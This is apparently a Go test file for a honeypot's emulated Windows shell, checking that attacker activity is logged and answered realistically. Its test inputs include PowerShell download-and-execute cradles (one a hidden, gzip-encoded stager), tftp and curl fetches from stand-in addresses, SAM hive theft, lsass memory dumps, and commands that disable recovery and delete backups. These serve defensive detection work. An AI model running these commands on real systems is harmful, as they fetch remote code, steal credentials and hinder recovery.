package winshell

import (
	"bytes"
	"compress/gzip"
	"context"
	"crypto/tls"
	"encoding/base64"
	"encoding/binary"
	"slices"
	"strings"
	"testing"

	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/shell"
)

// Each of these is a way to fetch or drop something that scripts of attackers use, and each must leave its address or
// its file in the record.
func TestLoadersAreRecorded(t *testing.T) {
	for _, x := range []struct{ name, script, want string }{
		{`a stage in gzip that a second PowerShell unpacks`, `if([IntPtr]::Size -eq 4){$b='powershell.exe'}else{$b=$env:windir+'\syswow64\WindowsPowerShell\v1.0\powershell.exe'};$s=New-Object System.Diagnostics.ProcessStartInfo;$s.FileName=$b;$s.Arguments='-nop -w hidden -c &([scriptblock]::create((New-Object System.IO.StreamReader(New-Object System.IO.Compression.GzipStream((New-Object System.IO.MemoryStream(,[System.Convert]::FromBase64String(''H4sIAEKdLGsC//N0jVDQ0PBLLdf1T8pKTS5R8Est0QtPTXLOyUzNK9HUc8kvz8vJT0wJLinKzEvXUM8oKSmw0tc3MjDWM9AzNDTWs7TUzy1OU9fUBADFBHqLSgAAAA==''))),[System.IO.Compression.CompressionMode]::Decompress))).ReadToEnd()))';$s.UseShellExecute=$false;$s.RedirectStandardOutput=$true;$s.WindowStyle='Hidden';$s.CreateNoWindow=$true;$p=[System.Diagnostics.Process]::Start($s);`,
			`file.download http://203.0.113.99/msf`},
		{`an XMLHTTP object`, `$x=New-Object -ComObject MsXml2.ServerXmlHttp;$x.Open('GET','http://203.0.113.98/xml',$false);$x.Send();IEX $x.ResponseText`,
			`file.download http://203.0.113.98/xml`},
		{`a WebRequest`, `$r=[Net.WebRequest]::Create('http://203.0.113.97/wr').GetResponse();(New-Object IO.StreamReader($r.GetResponseStream())).ReadToEnd()|iex`,
			`file.download http://203.0.113.97/wr`},
		{`a block for Invoke-Command`, `Invoke-Command -ScriptBlock {iwr http://203.0.113.96/icm}`,
			`file.download http://203.0.113.96/icm`},
		{`a method named by an expression`, `$w=New-Object Net.WebClient; $a='http://203.0.113.95/comp'; $w.('Down'+'loadString').Invoke($a)`,
			`file.download http://203.0.113.95/comp`},
		{`text in base64 that an unknown class takes`, `$q=[Foo.Bar]::Baz('SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA5ADQALwB1ACcAKQA='); $q.Go('http://'+'203.0.113.93/pieces')`,
			`file.download http://203.0.113.94/u`},
		{`an address in pieces that an unknown class takes`, `$q=[Foo.Bar]::Baz('SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA5ADQALwB1ACcAKQA='); $q.Go('http://'+'203.0.113.93/pieces')`,
			`file.download http://203.0.113.93/pieces`},
		{`a program for forfiles`, `forfiles /p C:\Windows\System32 /m notepad.exe /c "cmd /c curl http://203.0.113.92/ff"`,
			`file.download http://203.0.113.92/ff`},
		{`tftp`, `tftp -i 203.0.113.91 GET a.exe b.exe`,
			`file.download tftp://203.0.113.91/a.exe`},
		{`a stream that saves to a file`, `$s=New-Object -Com ADODB.Stream;$s.Type=1;$s.Open();$s.Write([byte[]](77,90,1,2));$s.SaveToFile('C:\ProgramData\p.exe',2);dir C:\ProgramData\p.exe; $w=New-Object -Com WScript.Shell; $w.Exec('cmd /c whoami').StdOut.ReadAll()`,
			`file.upload C:\ProgramData\p.exe`},
	} {
		r := open(t, true)
		r.run(x.script)
		var got []string
		r.end()
		for _, e := range r.mem.Events() {
			got = append(got, string(e.Kind)+" "+e.URL+e.File)
		}
		if !slices.ContainsFunc(got, func(s string) bool { return strings.HasPrefix(s, x.want) }) {
			t.Errorf("%s: no %q in %q", x.name, x.want, got)
		}
	}
}

// A script that nothing here can run is still taken apart: what it holds in layers is written down.
func TestSalvageOpensLayers(t *testing.T) {
	var zipped bytes.Buffer
	z := gzip.NewWriter(&zipped)
	_, _ = z.Write([]byte("Invoke-Unknown -Uri http://203.0.113.80/inner -Key " + strings.Repeat("k", 40)))
	_ = z.Close()
	inner := base64.StdEncoding.EncodeToString([]byte("$z=[No.Such]::Open('" + base64.StdEncoding.EncodeToString(zipped.Bytes()) + "')"))
	r := open(t, true)
	r.run("[Other.Thing]::Run('" + inner + "')")
	found, script := false, false
	r.end()
	for _, e := range r.mem.Events() {
		found = found || e.Kind == event.Download && e.URL == "http://203.0.113.80/inner"
		script = script || e.Kind == "script.run" && strings.Contains(e.Command, "Invoke-Unknown")
	}
	if !found || !script {
		t.Errorf("address %v, text %v: %+v", found, script, r.mem.Events())
	}
	// A script that is understood is not searched: its strings are only strings.
	r = open(t, true)
	r.run("$a = 'http://203.0.113.81/quiet'; $a.Length")
	if n := len(r.events(event.Download)); n != 0 {
		t.Errorf("%d downloads that nobody made", n)
	}
}

func FuzzSalvage(f *testing.F) {
	f.Add("[A.B]::C('H4sIAAAAAAAA/8pIzcnJBwQAAP//hqYQNgUAAAA=')", []byte("\x1f\x8b\x08"))
	r := open(f, true)
	f.Cleanup(r.end)
	f.Fuzz(func(_ *testing.T, s string, b []byte) {
		t := &traces{odd: true}
		t.text(s)
		t.text(base64.StdEncoding.EncodeToString(b))
		t.blob(b)
		t.link(s)
		r.salvage(context.Background(), t)
	})
}

// Names are looked up in one place for the whole machine: a public one has its real sort of address, one that nobody has
// fails, and the hosts file comes first.
func TestNamesResolveOnce(t *testing.T) {
	r := open(t, false)
	defer r.end()
	if got := r.run("nslookup google.com"); !strings.Contains(got, "Non-authoritative answer:") || strings.Contains(got, "203.0.113.") {
		t.Errorf("google.com: %s", got)
	}
	if got := r.run("ping -n 1 qzx-no-such-name.example"); got != "Ping request could not find host qzx-no-such-name.example. Please check the name and try again.\n" {
		t.Errorf("a name that nobody has: %q", got)
	}
	r.run(`echo 198.51.100.77 update.example>> C:\Windows\System32\drivers\etc\hosts`)
	if got := r.run("ping -n 1 update.example"); !strings.Contains(got, "[198.51.100.77]") {
		t.Errorf("the hosts file: %q", got)
	}
	dc, a := controller(r.m)
	if got := r.run("ping -n 1 " + dc); !strings.Contains(got, a.String()) {
		t.Errorf("the domain controller: %q", got)
	}
}

func TestObjectsForOtherServices(t *testing.T) {
	r := open(t, false)
	defer r.end()
	ctx := context.Background()
	if _, ok := r.COM("No.Such.Thing"); ok {
		t.Error("any class is there")
	}
	sh, ok := r.COM("wscript.shell")
	if !ok {
		t.Fatal("no WScript.Shell")
	}
	if n, err := sh.Call(ctx, "Run", "cmd /c echo hi> C:\\Users\\Public\\com.txt", int64(0), true); err != nil || n != int64(0) {
		t.Errorf("%v, %v", n, err)
	}
	x, err := sh.Call(ctx, "Exec", "cmd /c type C:\\Users\\Public\\com.txt")
	if err != nil {
		t.Fatal(err)
	}
	out, err := x.(*COM).Get(ctx, "StdOut")
	if err != nil {
		t.Fatal(err)
	}
	if s, err := out.(*COM).Call(ctx, "ReadAll"); err != nil || s != "hi\r\n" {
		t.Errorf("%q, %v", s, err)
	}
	if _, err := sh.Call(ctx, "Frobnicate"); err == nil {
		t.Error("any method works")
	}
}

// What people look at after they have stolen the accounts.
func TestStolenHives(t *testing.T) {
	r := open(t, false)
	for _, x := range [][2]string{{`reg save HKLM\SAM C:\Windows\Temp\1 /y`, "1"}, {`copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SAM C:\Windows\Temp\2`, "2"}, {`esentutl /y C:\Windows\System32\config\SAM /d C:\Windows\Temp\3 /vss`, "3"}} {
		r.run(x[0])
		b, err := r.disk.Read(`C:\Windows\Temp\` + x[1])
		if err != nil || len(b) < 8192 {
			t.Errorf("%s: %d bytes, %v", x[0], len(b), err)
			continue
		}
		sum := uint32(0)
		for i := range 127 {
			sum ^= binary.LittleEndian.Uint32(b[4*i:])
		}
		if string(b[:4]) != "regf" || string(b[4096:4100]) != "hbin" || binary.LittleEndian.Uint32(b[508:]) != sum || int(binary.LittleEndian.Uint32(b[40:]))+4096 != len(b) || bytes.Contains(b, []byte("DOS mode")) {
			t.Errorf("%s: not a hive: % x", x[0], b[:48])
		}
	}
	if n := len(r.events("registry.save")); n != 3 {
		t.Errorf("%d thefts recorded", n)
	}
}

func TestMemoryDumps(t *testing.T) {
	r := open(t, false)
	r.run(`rundll32 C:\windows\system32\comsvcs.dll, MiniDump 1128 C:\Windows\Temp\l.dmp full`)
	r.run(`rundll32 comsvcs.dll,#24 1128 C:\Windows\Temp\m.dmp full`)
	if err := r.Put(`C:\Users\Public\procdump64.exe`, []byte("MZ"), "test"); err != nil {
		t.Fatal(err)
	}
	if got := r.run(`C:\Users\Public\procdump64.exe -accepteula -ma lsass.exe C:\Windows\Temp\p`); !strings.Contains(got, "Dump 1 complete:") {
		t.Errorf("procdump says %q", got)
	}
	for _, n := range []string{"l.dmp", "m.dmp", "p.dmp"} {
		_, i, err := r.disk.Find(`C:\Windows\Temp\` + n)
		if err != nil || i.Len() < 40<<20 {
			t.Errorf("%s: %v, %d bytes", n, err, i.Len())
		}
	}
	e := r.events("process.dump")
	if len(e) != 3 || e[0].Data["process"] != "lsass.exe" || !strings.HasSuffix(e[0].File, `\l.dmp`) {
		t.Errorf("%+v", e)
	}
}

// Attackers ask for the domain first, and look again at what they have changed.
func TestTheDomainAndWhatSticks(t *testing.T) {
	r := open(t, false)
	defer r.end()
	dc, _ := controller(r.m)
	admin := r.m.Story.People[0].Login
	for _, x := range []struct{ in, want, not string }{
		{"nltest /dclist:", `\\` + dc + "." + Domain(r.m), "1355"},
		{"nltest /domain_trusts", "(Primary Domain)", "1355"},
		{"nltest /dsgetdc:nowhere.lan", "ERROR_NO_SUCH_DOMAIN", "Address"},
		{`net group "domain admins" /domain`, admin, "1355"},
		{"net user " + admin + " /domain", "*Domain Admins", "could not be found"},
		{"net user nobody-here /domain", "The user name could not be found.", "Full Name"},
		{"net view", `\\` + dc, "1231"},
		{"bcdedit /set {default} recoveryenabled no & bcdedit", "recoveryenabled         No", "recoveryenabled         Yes"},
		{"qwinsta", "rdp-tcp                                 65536  Listen", "LOGON TIME"},
		{"query session", "SESSIONNAME", "LOGON TIME"},
		{"quser", "LOGON TIME", "SESSIONNAME       USERNAME"},
		{"schtasks /create /tn zz /tr calc.exe /sc daily & schtasks /query /tn zz /v /fo list", "11/30/1999 12:00:00 AM", BootTime(r.m).Format("1/2/2006")},
		{"schtasks /run /tn zz & schtasks /query /tn zz /v /fo list", "Last Result:                          0", "11/30/1999"},
		{"arp -a", strings.ToLower(dashes(r.m.Seed.MAC("mac/gw", "00:1c:73"))), "nothing"},
		{"ping -n 1 " + r.m.PrivateIP.String(), "TTL=64", "TTL=128"},
		{"powershell Get-ExecutionPolicy -List", " LocalMachine    RemoteSigned", "nothing"},
		{"powershell $ExecutionContext.SessionState.LanguageMode", "FullLanguage", "nothing"},
		{"powershell (gp 'registry::HKLM\\System\\CurrentControlSet\\Services\\*').PSChildName", "WinDefend", "does not exist"},
		{"wbadmin delete catalog -quiet", "successfully deleted", "not recognized"},
		{"winrs -r:localhost whoami", `\administrator`, "not recognized"},
	} {
		if got := r.run(x.in); !strings.Contains(got, x.want) || strings.Contains(got, x.not) {
			t.Errorf("%s: want %q, not %q:\n%s", x.in, x.want, x.not, got)
		}
	}
	for _, p := range []string{"dism", "forfiles", "fltmc", "driverquery", "mountvol", "esentutl"} {
		if got := r.run(p); strings.Contains(got, "not recognized") {
			t.Errorf("%s: %s", p, got)
		}
	}
	s := open(t, false, func(o *shell.Options) { o.User = `NT AUTHORITY\SYSTEM` })
	defer s.end()
	if got := s.run("whoami /all"); !strings.Contains(got, "S-1-16-16384") || strings.Contains(got, "NTLM Authentication") {
		t.Errorf("SYSTEM: %s", got)
	}
}

func TestEachProgramHasItsCertificate(t *testing.T) {
	r := open(t, false)
	defer r.end()
	serials := map[string]bool{}
	for by, days := range map[Program]int{RemoteDesktop: 183, WinRM: 365, SQLServer: 30 * 365} {
		s, err := certificate(r.m, by)
		if err != nil {
			t.Fatal(err)
		}
		c, err := s.Get(&tls.ClientHelloInfo{})
		if err != nil {
			t.Fatal(err)
		}
		l := c.Leaf
		serials[l.SerialNumber.String()] = true
		if got := int(l.NotAfter.Sub(l.NotBefore).Hours() / 24); got != days || l.IsCA || l.PublicKeyAlgorithm.String() != "RSA" {
			t.Errorf("%s: %d days, %v, CA %v", by, got, l.PublicKeyAlgorithm, l.IsCA)
		}
		if by == SQLServer && (l.Subject.CommonName != "SSL_Self_Signed_Fallback" || l.NotBefore.Before(BootTime(r.m))) {
			t.Errorf("SQL Server: %s from %v", l.Subject.CommonName, l.NotBefore)
		}
	}
	if len(serials) != 3 {
		t.Error("two programs share a certificate")
	}
}
